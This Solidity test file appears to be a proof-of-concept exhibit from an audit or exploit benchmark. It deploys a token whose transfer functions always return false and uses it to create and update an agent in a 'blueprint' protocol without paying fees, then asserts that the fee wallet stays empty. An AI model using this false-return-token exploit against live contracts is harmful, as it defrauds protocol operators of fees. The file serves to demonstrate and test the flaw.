// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract FalseReturnToken_9015_L02_r3 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function decimals() external pure returns (uint8) {
        return 18;
    }

    function transferFrom(address, address, uint256) external pure returns (bool) {
        return false;
    }

    function transfer(address, uint256) external pure returns (bool) {
        return false;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }
}

contract Exploit_9015_L02_r3 is ExhibitHarness {
    function _setupPayment(address token) private {
        blueprint.addPaymentAddress(token);
        blueprint.setCreateAgentTokenCost(token, 100e18);
        blueprint.setUpdateCreateAgentTokenCost(token, 50e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        FalseReturnToken_9015_L02_r3 token = new FalseReturnToken_9015_L02_r3();
        _measureToken(address(token));
        _protocol(address(blueprint));

        address attacker = address(0xB0B);
        address worker = address(0xC0C);
        _attacker(attacker);

        _setupPayment(address(token));

        bytes32 pid = bytes32(uint256(1));
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, proposal, address(0), url, address(token)
        );

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(
            address(token), pid, requestID, "updatedBase64Config"
        );

        assertEq(
            token.balanceOf(blueprint.feeCollectionWalletAddress()),
            0,
            "fee wallet should remain unpaid"
        );
    }
}
